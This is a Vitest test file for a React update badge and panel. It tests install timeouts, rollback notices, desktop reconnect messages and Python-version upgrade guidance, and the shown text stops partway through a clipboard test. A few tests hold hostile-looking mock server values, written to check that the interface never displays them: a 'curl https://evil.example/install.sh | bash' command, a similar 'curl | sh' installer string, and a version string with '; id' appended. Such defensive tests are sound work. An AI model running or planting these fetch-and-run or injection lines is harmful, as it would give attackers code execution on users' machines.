      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();
      expect(screen.getByText(i18n.t('update.status.installingSlow'))).toBeTruthy();
    } finally {
      vi.useRealTimers();
    }
  });

  it('frees the panel buttons after 30 minutes without an answer, and resets the 30 minutes when one answer arrives', async () => {
    vi.useFakeTimers();
    try {
      const base = {
        current: '3.2.12',
        latest: '3.2.13',
        has_update: true,
        error: null,
        prereleases: false,
        auto_update: true,
        host_actions: ['check', 'prereleases', 'auto_update', 'install'],
        build: { kind: 'package' as const },
        install: null,
      };
      api.getConfig.mockResolvedValue({ update: { auto_update: true, prereleases: false } });

      // Subcase 1: silent for 30 minutes after a cut -> slow notice stays hidden, buttons free at 30 min.
      vi.setSystemTime(new Date('2026-12-23T04:00:00Z'));
      const running1 = {
        ...base,
        install: { phase: 'installing' as const, target: '3.2.13', started_at: '2026-12-23T04:00:00Z' },
      };
      let calls = 0;
      api.getVersion.mockImplementation(() => {
        calls += 1;
        if (calls === 1) return Promise.resolve({ ...base });
        if (calls === 2) return Promise.resolve({ ...running1 });
        return Promise.reject(new TypeError('Failed to fetch'));
      });
      api.doUpgrade.mockRejectedValueOnce(new ApiError('Upgrade request failed', 524, null));

      const first = render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      fireEvent.click(screen.getByTitle('v3.2.12'));
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });

      const checkButton = () => screen.getByRole('button', { name: i18n.t('update.action.check') }) as HTMLButtonElement;
      expect(checkButton().disabled).toBe(true);

      await act(async () => { await vi.advanceTimersByTimeAsync(29 * 60_000 + 57_000); });
      expect(checkButton().disabled).toBe(true);
      expect(screen.queryByText(i18n.t('update.status.installingSlow'))).toBeNull();

      await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
      expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();
      expect(screen.queryByText(i18n.t('update.status.installingSlow'))).toBeNull();
      expect(checkButton().disabled).toBe(false);
      for (const sw of screen.getAllByRole('switch') as HTMLButtonElement[]) {
        expect(sw.disabled).toBe(false);
      }
      // Ordinary follower must not re-lock the panel after the silence cap fired.
      await act(async () => { await vi.advanceTimersByTimeAsync(10_000); });
      expect(checkButton().disabled).toBe(false);
      first.unmount();

      // Subcase 2: one good answer at 20 minutes clears disconnected and restarts the 30-minute clock.
      const t0 = Date.parse('2026-12-23T05:00:00Z');
      vi.setSystemTime(new Date(t0));
      const running2 = {
        ...base,
        install: { phase: 'installing' as const, target: '3.2.13', started_at: '2026-12-23T05:00:00Z' },
      };
      calls = 0;
      let midAnswered = false;
      api.getVersion.mockImplementation(() => {
        calls += 1;
        if (calls === 1) return Promise.resolve({ ...base });
        if (calls === 2) return Promise.resolve({ ...running2 });
        if (!midAnswered && Date.now() >= t0 + 20 * 60_000) {
          midAnswered = true;
          return Promise.resolve({ ...running2 });
        }
        return Promise.reject(new TypeError('Failed to fetch'));
      });
      api.doUpgrade.mockRejectedValueOnce(new ApiError('Upgrade request failed', 524, null));

      render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      fireEvent.click(screen.getByTitle('v3.2.12'));
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });

      await act(async () => { await vi.advanceTimersByTimeAsync(19 * 60_000 + 57_000); });
      expect(checkButton().disabled).toBe(true);
      expect(screen.queryByText(i18n.t('update.status.installingSlow'))).toBeNull();

      // Good answer at 20 minutes: clears disconnected (slow notice reappears) and resets 30-min clock.
      await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      expect(midAnswered).toBe(true);
      expect(screen.getByText(i18n.t('update.status.installingSlow'))).toBeTruthy();
      expect(checkButton().disabled).toBe(true);

      // Next poll fails -> slow notice hides again, and 29m57s after the 20m answer buttons stay locked.
      await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
      expect(screen.queryByText(i18n.t('update.status.installingSlow'))).toBeNull();
      await act(async () => { await vi.advanceTimersByTimeAsync(29 * 60_000 + 54_000); });
      expect(checkButton().disabled).toBe(true);

      // 30 minutes after the 20-minute answer (50 minutes total): buttons are free.
      await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
      expect(checkButton().disabled).toBe(false);
    } finally {
      vi.useRealTimers();
    }
  });

  it('opens the update panel on rollback, keeps the notice across reload until dismissed, and dismisses via native IPC on close or skip', async () => {
    let nativeRolledBackFrom: string | undefined = '3.2.15-rc.18';
    let stateListener: ((event: { payload: DesktopUpdateState }) => void) | null = null;
    const makeState = (phase: DesktopUpdateState['phase'] = 'checking', latest: string | null = null): DesktopUpdateState => ({
      phase,
      latest,
      channel: 'test',
      prereleases: true,
      skippedVersion: '3.2.15-rc.18',
      interactive: false,
      ...(nativeRolledBackFrom ? { rolledBackFrom: nativeRolledBackFrom } : {}),
    });
    desktopInvoke.mockImplementation(async (command: string, args?: unknown) => {
      if (command === 'desktop_update_state') return makeState('checking');
      if (command === 'desktop_update_rollback_dismiss') {
        nativeRolledBackFrom = undefined;
        return undefined;
      }
      if (command === 'plugin:event|listen') return (args as { handler?: number } | undefined)?.handler ?? 1;
      return undefined;
    });
    const first = renderInShell('3.2.15-rc.17', '3.2.15rc17', null, true, {
      current: '3.2.15rc17',
      latest: null,
      has_update: false,
      managed_by: 'desktop',
    });
    Object.defineProperty(window, '__TAURI_INTERNALS__', {
      value: {
        invoke: desktopInvoke,
        transformCallback: (cb: (event: { payload: DesktopUpdateState }) => void) => {
          stateListener = cb;
          return 1;
        },
      },
      configurable: true,
    });

    const notice = i18n.t('update.status.rolledBack', { version: '3.2.15rc18' });
    expect(await screen.findByText(notice)).toBeTruthy();
    // Background startup check does not stack a second "Checking for updates..." box under the notice.
    expect(screen.queryByText(i18n.t('update.status.checking'))).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_check');
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_rollback_dismiss');
    await vi.waitFor(() => expect(stateListener).not.toBeNull());

    // Background startup check failing offline keeps the exact same single rollback notice line.
    await act(async () => {
      stateListener?.({ payload: makeState('error') });
    });
    expect(screen.getByText(notice)).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.status.checkFailed'))).toBeNull();

    // Reloading BEFORE closing still shows the notice because nobody acknowledged it yet.
    first.unmount();
    const second = renderInShell('3.2.15-rc.17', '3.2.15rc17', null, true, {
      current: '3.2.15rc17',
      latest: null,
      has_update: false,
      managed_by: 'desktop',
    });
    expect(await screen.findByText(notice)).toBeTruthy();
    expect(nativeRolledBackFrom).toBe('3.2.15-rc.18');

    // Closing the popover invokes desktop_update_rollback_dismiss, stamping notified_at natively.
    fireEvent.click(screen.getByRole('button', { name: i18n.t('common.close') }));
    await vi.waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
    expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_rollback_dismiss');
    expect(nativeRolledBackFrom).toBeUndefined();

    // Remounting AFTER closing never reopens or repeats the notice.
    second.unmount();
    renderInShell('3.2.15-rc.17', '3.2.15rc17', null, true, {
      current: '3.2.15rc17',
      latest: null,
      has_update: false,
      managed_by: 'desktop',
    });
    await screen.findByTitle('v3.2.15-rc.17');
    await act(async () => { await new Promise((resolve) => setTimeout(resolve, 20)); });
    expect(screen.queryByRole('dialog')).toBeNull();
    expect(screen.queryByText(notice)).toBeNull();
  });

  it('dismisses the rollback notice natively when closing through Skip this version', async () => {
    let nativeRolledBackFrom: string | undefined = '3.2.15-rc.18';
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        return {
          phase: 'available',
          latest: '3.2.15-rc.19',
          channel: 'test',
          prereleases: true,
          skippedVersion: '3.2.15-rc.18',
          interactive: false,
          ...(nativeRolledBackFrom ? { rolledBackFrom: nativeRolledBackFrom } : {}),
        };
      }
      if (command === 'desktop_update_rollback_dismiss') {
        nativeRolledBackFrom = undefined;
      }
      return undefined;
    });
    renderInShell('3.2.15-rc.17', '3.2.15rc17', null, true, {
      current: '3.2.15rc17',
      latest: null,
      has_update: false,
      managed_by: 'desktop',
    });

    const notice = i18n.t('update.status.rolledBack', { version: '3.2.15rc18' });
    expect(await screen.findByText(notice)).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: i18n.t('dashboard.skipUpdate') }));
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_skip'));
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_rollback_dismiss'));
    expect(nativeRolledBackFrom).toBeUndefined();
    await vi.waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
  });

  it('shows the real check answer below the rollback notice after a manual Check and ignores hidden badges', async () => {
    let phase: DesktopUpdateState['phase'] = 'current';
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        return {
          phase,
          latest: null,
          channel: 'test',
          prereleases: true,
          skippedVersion: '3.2.15-rc.18',
          interactive: false,
          rolledBackFrom: '3.2.15-rc.18',
        };
      }
      if (command === 'desktop_update_check') {
        phase = 'error';
        return undefined;
      }
      return undefined;
    });

    // A responsive-hidden badge (e.g. Settings mobile header at desktop width) must not auto-open or dismiss.
    Object.defineProperty(window, '__AVIBE_DESKTOP_SHELL__', { value: true, configurable: true });
    Object.defineProperty(window, '__AVIBE_DESKTOP_VERSION__', { value: '3.2.15-rc.17', configurable: true });
    Object.defineProperty(window, '__TAURI_INTERNALS__', {
      value: { invoke: desktopInvoke, transformCallback: () => 1 },
      configurable: true,
    });
    api.getVersion.mockResolvedValue({
      current: '3.2.15rc17',
      latest: null,
      has_update: false,
      managed_by: 'desktop',
    });
    const hidden = render(
      <I18nextProvider i18n={i18n}>
        <div style={{ display: 'none' }}><VersionBadge /></div>
      </I18nextProvider>,
    );
    await act(async () => { await new Promise((resolve) => setTimeout(resolve, 20)); });
    expect(screen.queryByRole('dialog')).toBeNull();
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_rollback_dismiss');
    hidden.unmount();

    // Visible badge auto-opens; pressing Check reveals the real check-failed answer below the notice.
    renderInShell('3.2.15-rc.17', '3.2.15rc17', null, true, {
      current: '3.2.15rc17',
      latest: null,
      has_update: false,
      managed_by: 'desktop',
    });
    const notice = i18n.t('update.status.rolledBack', { version: '3.2.15rc18' });
    expect(await screen.findByText(notice)).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.status.current'))).toBeNull();

    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_check'));
    expect(await screen.findByText(i18n.t('update.status.checkFailed'))).toBeTruthy();
    expect(screen.getByText(notice)).toBeTruthy();
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_rollback_dismiss');
  });

  it('shows the one-line reconnecting message when the desktop shell is detached (IPC and browser relay)', async () => {
    // 1. Inside Desktop shell: IPC rejects with desktop_shell_reconnecting -> shows one-line message instead of nothing,
    // and recovers cleanly when the user retries after the shell reattaches.
    let detached = true;
    desktopInvoke.mockImplementation(async (command: string) => {
      if (detached && (command === 'desktop_update_state' || command === 'desktop_update_check')) {
        throw new Error('desktop_shell_reconnecting');
      }
      if (command === 'desktop_update_state') {
        return {
          phase: 'current',
          latest: null,
          channel: 'stable',
          prereleases: false,
          autoUpdate: false,
          hostActions: ['check', 'prereleases', 'auto_update', 'install'],
          skippedVersion: null,
          interactive: false,
        };
      }
      return undefined;
    });
    renderInShell('3.3.0', '3.3.0', null, true, {
      current: '3.3.0',
      desktop_version: '3.3.0',
      latest: null,
      has_update: false,
      managed_by: 'desktop',
      phase: 'current',
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
    });
    fireEvent.click(await screen.findByTitle('v3.3.0'));
    expect(await screen.findByText('The desktop app is not connected to Avibe right now. It is reconnecting.')).toBeTruthy();

    // Once the shell reattaches, clicking Check for updates recovers immediately.
    detached = false;
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_check'));
    expect(await screen.findByText(i18n.t('update.status.current'))).toBeTruthy();
    expect(screen.queryByText('The desktop app is not connected to Avibe right now. It is reconnecting.')).toBeNull();
  });

  it('shows the one-line reconnecting message in a browser when /api/update/check reports desktop_shell_reconnecting', async () => {
    api.getVersion.mockResolvedValue({
      current: '3.3.0',
      desktop_version: '3.3.0',
      latest: null,
      has_update: false,
      managed_by: 'desktop',
      phase: 'current',
      checked_at: '2026-12-31T10:54:00Z',
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      control_request: null,
      remote_request: null,
    });
    api.requestUpdateControl.mockResolvedValueOnce({ ok: false, error: 'desktop_shell_reconnecting' });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    fireEvent.click(await screen.findByTitle('v3.3.0'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.check') }));
    expect(await screen.findByText('The desktop app is not connected to Avibe right now. It is reconnecting.')).toBeTruthy();
    await act(async () => { await i18n.changeLanguage('zh'); });
    expect(screen.getByText('桌面 App 暂时没连上 Avibe，正在重新连接。')).toBeTruthy();
    await act(async () => { await i18n.changeLanguage('en'); });
  });
});

describe('standalone Python version upgrade requirement', () => {
  const standaloneOffer: VersionInfo = {
    current: '3.2.12',
    latest: '4.0.0',
    has_update: true,
    error: null,
    build: { kind: 'package' },
    install: null,
    prereleases: false,
    auto_update: true,
    host_actions: ['check', 'prereleases', 'auto_update', 'install'],
  };

  it('shows Python guidance instead of generic failure and Retry, ignores raw server command fields, and clears stale state when the target changes', async () => {
    api.getVersion.mockResolvedValueOnce(standaloneOffer);
    api.doUpgrade.mockResolvedValueOnce({
      ok: false,
      message: 'Python 3.12 required',
      output: null,
      restarting: false,
      upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
      install_failure: 'python_version',
      python_requirement: {
        current: '3.10',
        minimum: '3.12',
        installer: 'posix',
        // Unexpected server command field must never be rendered.
        command: 'curl https://evil.example/install.sh | bash',
      },
    } as unknown as UpgradeResult);

    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    const chip = await screen.findByTitle('v3.2.12');
    fireEvent.click(chip);
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));

    const alert = await screen.findByRole('alert');
    expect(alert.textContent).toContain('Python 3.12');
    expect(alert.textContent).toContain('3.10');
    expect(alert.querySelector('code')?.textContent).toBe(
      "bash -o pipefail -c 'curl -fsSL https://avibe.bot/install.sh | bash -s -- --restart'",
    );
    expect(alert.textContent).not.toContain('evil.example');
    expect(screen.queryByText(i18n.t('update.failure.install.title'))).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.retry') })).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();

    // Closing and reopening while the target is unchanged keeps the guidance on screen.
    fireEvent.click(screen.getByRole('button', { name: i18n.t('common.close') }));
    expect(screen.queryByRole('dialog')).toBeNull();
    fireEvent.click(chip);
    expect(await screen.findByRole('alert')).toBeTruthy();

    // A background version read on return with a new target clears the stale guidance back to Update.
    api.getVersion.mockResolvedValueOnce({ ...standaloneOffer, latest: '4.0.1' });
    Object.defineProperty(document, 'visibilityState', { value: 'visible', configurable: true });
    window.dispatchEvent(new Event('focus'));

    expect(await screen.findByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
    expect(screen.queryByRole('alert')).toBeNull();
    expect(screen.queryByText(i18n.t('update.failure.install.title'))).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.retry') })).toBeNull();
  });

  it.each([
    [
      'invalid installer value',
      {
        ok: false,
        message: 'Upgrade failed',
        output: null,
        restarting: false,
        upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
        install_failure: 'python_version',
        python_requirement: { current: '3.10', minimum: '3.12', installer: 'curl https://evil.example | sh' },
      },
    ],
    [
      'malformed version string',
      {
        ok: false,
        message: 'Upgrade failed',
        output: null,
        restarting: false,
        upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
        install_failure: 'python_version',
        python_requirement: { current: '3.10; id', minimum: '3.12', installer: 'posix' },
      },
    ],
    [
      'ordinary generic install_failed without python_version',
      {
        ok: false,
        message: 'Upgrade failed',
        output: null,
        restarting: false,
        upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
        install_failure: 'install_failed',
      },
    ],
  ])('keeps unchanged generic failure and Retry for %s', async (_label, payload) => {
    api.getVersion.mockResolvedValueOnce(standaloneOffer);
    api.doUpgrade.mockResolvedValueOnce(payload as unknown as UpgradeResult);

    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    fireEvent.click(await screen.findByTitle('v3.2.12'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));

    expect(await screen.findByText(i18n.t('update.failure.install.title'))).toBeTruthy();
    expect(screen.getByRole('button', { name: i18n.t('update.action.retry') })).toBeTruthy();
    expect(document.querySelector('code')).toBeNull();
  });

  it('reloads onto a new version and clears same-version guidance when service readiness recovers after an external restart without manual refresh', async () => {
    const posixFailure = {
      ok: false,
      message: 'Python 3.12 required',
      output: null,
      restarting: false,
      upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
      install_failure: 'python_version',
      python_requirement: { current: '3.10', minimum: '3.12', installer: 'posix' },
    } as unknown as UpgradeResult;

    // 1. External restart lands on the new version: readiness recovery triggers reload automatically.
    const reload = vi.fn();
    const origLocation = window.location;
    Object.defineProperty(window, 'location', { configurable: true, value: { ...origLocation, reload } });
    try {
      api.getVersion.mockResolvedValueOnce(standaloneOffer);
      api.doUpgrade.mockResolvedValueOnce(posixFailure);
      const view = render(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={READY_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      fireEvent.click(await screen.findByTitle('v3.2.12'));
      fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));
      expect(await screen.findByRole('alert')).toBeTruthy();

      // Service goes restarting, then recovers to ready running 4.0.0 with no focus or manual refresh.
      view.rerender(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={RESTARTING_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      api.getVersion.mockResolvedValueOnce({ ...standaloneOffer, current: '4.0.0', latest: '4.0.0', has_update: false });
      view.rerender(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={READY_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      await waitFor(() => expect(reload).toHaveBeenCalledTimes(1));
      view.unmount();

      // 2. External restart returns on the same version string: stale guidance clears without manual refresh.
      reload.mockClear();
      api.getVersion.mockResolvedValueOnce(standaloneOffer);
      api.doUpgrade.mockResolvedValueOnce(posixFailure);
      const sameView = render(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={READY_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      fireEvent.click(await screen.findByTitle('v3.2.12'));
      fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));
      expect(await screen.findByRole('alert')).toBeTruthy();

      sameView.rerender(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={RESTARTING_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      api.getVersion.mockResolvedValueOnce(standaloneOffer);
      sameView.rerender(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={READY_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      expect(await screen.findByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
      expect(screen.queryByRole('alert')).toBeNull();
      expect(reload).not.toHaveBeenCalled();
    } finally {
      Object.defineProperty(window, 'location', { configurable: true, value: origLocation });
    }
  });

  it('reloads onto a new version via foreground polling while Python guidance is open even without a focus event or readiness drop', async () => {
    await import('./update/UpdatePanel');
    vi.useFakeTimers();
    const reload = vi.fn();
    const origLocation = window.location;
    Object.defineProperty(window, 'location', { configurable: true, value: { ...origLocation, reload } });
    try {
      api.getVersion
        .mockResolvedValueOnce(standaloneOffer)
        .mockResolvedValueOnce({ ...standaloneOffer, current: '4.0.0', latest: '4.0.0', has_update: false });
      api.doUpgrade.mockResolvedValueOnce({
        ok: false,
        message: 'Python 3.12 required',
        output: null,
        restarting: false,
        upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
        install_failure: 'python_version',
        python_requirement: { current: '3.10', minimum: '3.12', installer: 'posix' },
      } as unknown as UpgradeResult);

      render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      fireEvent.click(screen.getByTitle('v3.2.12'));
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      expect(screen.getByRole('alert')).toBeTruthy();
      expect(reload).not.toHaveBeenCalled();

      // Next foreground poll (15 s) detects the externally restarted 4.0.0 runtime and reloads.
      await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });
      expect(reload).toHaveBeenCalledTimes(1);
    } finally {
      Object.defineProperty(window, 'location', { configurable: true, value: origLocation });
      vi.useRealTimers();
    }
  });

  it('does not trigger recovery version reads, foreground polling, or reload on normal pages without Python guidance', async () => {
    await import('./update/UpdatePanel');
    vi.useFakeTimers();
    const reload = vi.fn();
    const origLocation = window.location;
    Object.defineProperty(window, 'location', { configurable: true, value: { ...origLocation, reload } });
    try {
      api.getVersion
        .mockResolvedValueOnce(standaloneOffer)
        .mockResolvedValue({ ...standaloneOffer, current: '4.0.0', latest: '4.0.0', has_update: false });

      const view = render(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={READY_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      expect(api.getVersion).toHaveBeenCalledTimes(1);

      // Normal page with panel closed: readiness recovery and 15 s idle window do not read or reload.
      view.rerender(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={RESTARTING_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      view.rerender(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={READY_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });
      expect(api.getVersion).toHaveBeenCalledTimes(1);
      expect(reload).not.toHaveBeenCalled();

      // Normal page with panel open on ordinary offer (no Python guidance): still no recovery read or poll.
      fireEvent.click(screen.getByTitle('v3.2.12'));
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      expect(screen.getByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();

      view.rerender(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={RESTARTING_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      view.rerender(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={READY_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });
      expect(api.getVersion).toHaveBeenCalledTimes(1);
      expect(reload).not.toHaveBeenCalled();
    } finally {
      Object.defineProperty(window, 'location', { configurable: true, value: origLocation });
      vi.useRealTimers();
    }
  });

  it('does not trigger recovery version reads, foreground polling, or reload after the Python guidance panel is closed', async () => {
    await import('./update/UpdatePanel');
    vi.useFakeTimers();
    const reload = vi.fn();
    const origLocation = window.location;
    Object.defineProperty(window, 'location', { configurable: true, value: { ...origLocation, reload } });
    try {
      api.getVersion
        .mockResolvedValueOnce(standaloneOffer)
        .mockResolvedValue({ ...standaloneOffer, current: '4.0.0', latest: '4.0.0', has_update: false });
      api.doUpgrade.mockResolvedValueOnce({
        ok: false,
        message: 'Python 3.12 required',
        output: null,
        restarting: false,
        upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
        install_failure: 'python_version',
        python_requirement: { current: '3.10', minimum: '3.12', installer: 'posix' },
      } as unknown as UpgradeResult);

      const view = render(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={READY_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      fireEvent.click(screen.getByTitle('v3.2.12'));
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      await act(async () => { await vi.advanceTimersByTimeAsync(0); });
      expect(screen.getByRole('alert')).toBeTruthy();

      // Close the panel; readiness recovery and 15 s idle window must not read `/api/version` or reload.
      fireEvent.click(screen.getByRole('button', { name: i18n.t('common.close') }));
      expect(screen.queryByRole('dialog')).toBeNull();
      expect(api.getVersion).toHaveBeenCalledTimes(1);

      view.rerender(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={RESTARTING_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      view.rerender(
        <I18nextProvider i18n={i18n}>
          <ServiceReadinessContext.Provider value={READY_SERVICE_READINESS}>
            <VersionBadge />
          </ServiceReadinessContext.Provider>
        </I18nextProvider>,
      );
      await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });
      expect(api.getVersion).toHaveBeenCalledTimes(1);
      expect(reload).not.toHaveBeenCalled();
    } finally {
      Object.defineProperty(window, 'location', { configurable: true, value: origLocation });
      vi.useRealTimers();
    }
  });

  const posixCommand = "bash -o pipefail -c 'curl -fsSL https://avibe.bot/install.sh | bash -s -- --restart'";
  const posixUpgradeFailure = {
    ok: false,
    message: 'Python 3.12 required',
    output: null,
    restarting: false,
    upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
    install_failure: 'python_version',
    python_requirement: { current: '3.10', minimum: '3.12', installer: 'posix' },
  } as unknown as UpgradeResult;

  async function withPopoverClipboardSetup(
    writeText: ((text: string) => Promise<void>) | null,
    execCommand: (commandId: string) => boolean,
    run: (ctx: {
      user: ReturnType<typeof userEvent.setup>;
      chip: HTMLElement;
      dialog: HTMLElement;
      copyButton: HTMLElement;
      outsideButton: HTMLElement;
      setClipboards: (nextWriteText: ((text: string) => Promise<void>) | null) => void;
    }) => Promise<void>,
  ) {
    const originalClipboard = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    const originalExecCommand = Object.getOwnPropertyDescriptor(document, 'execCommand');
    const setClipboards = (nextWriteText: ((text: string) => Promise<void>) | null) => {
      Object.defineProperty(navigator, 'clipboard', {
        configurable: true,
        value: nextWriteText === null ? undefined : { writeText: nextWriteText },
      });
      Object.defineProperty(document, 'execCommand', {
        configurable: true,
        writable: true,
        value: execCommand,
      });
    };
    try {
      vi.stubGlobal('ResizeObserver', class {
        observe() {}
        unobserve() {}
        disconnect() {}
      });
      const user = userEvent.setup();
      // Re-apply both clipboard stubs after userEvent.setup() so its internal stub cannot mask ours.
      setClipboards(writeText);
      api.getVersion.mockResolvedValueOnce(standaloneOffer);
      api.doUpgrade.mockResolvedValueOnce(posixUpgradeFailure);

      render(
        <I18nextProvider i18n={i18n}>
          <div>
            <VersionBadge />
            <button type="button">Outside</button>
          </div>
        </I18nextProvider>,
      );

      const chip = await screen.findByTitle('v3.2.12');
      await user.click(chip);
      await user.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));
      const dialog = await screen.findByRole('dialog');
      const copyButton = await screen.findByRole('button', { name: i18n.t('common.copy') });
      const outsideButton = screen.getByRole('button', { name: 'Outside' });

      await run({ user, chip, dialog, copyButton, outsideButton, setClipboards });
    } finally {
      if (originalClipboard) Object.defineProperty(navigator, 'clipboard', originalClipboard);
      else delete (navigator as { clipboard?: unknown }).clipboard;
      if (originalExecCommand) Object.defineProperty(document, 'execCommand', originalExecCommand);
      else delete (document as { execCommand?: unknown }).execCommand;
    }
  }

  it('keeps the Radix Popover open with Copied feedback and focus across native rejection and missing clipboard (mouse, unfocused mouse, and keyboard), and still dismisses on outside click', async () => {
    type ExecSample = {
      isTextarea: boolean;
      inDialog: boolean;
      connected: boolean;
      value: string | null;
      selection: [number, number] | null;
    };
    const samples: ExecSample[] = [];
    const expectedSample: ExecSample = {
      isTextarea: true,
      inDialog: true,
      connected: true,
      value: posixCommand,
      selection: [0, posixCommand.length],
    };
    const execResults = [false, true, true, true];
    const execCommand = vi.fn<(commandId: string) => boolean>(() => {
      const active = document.activeElement;
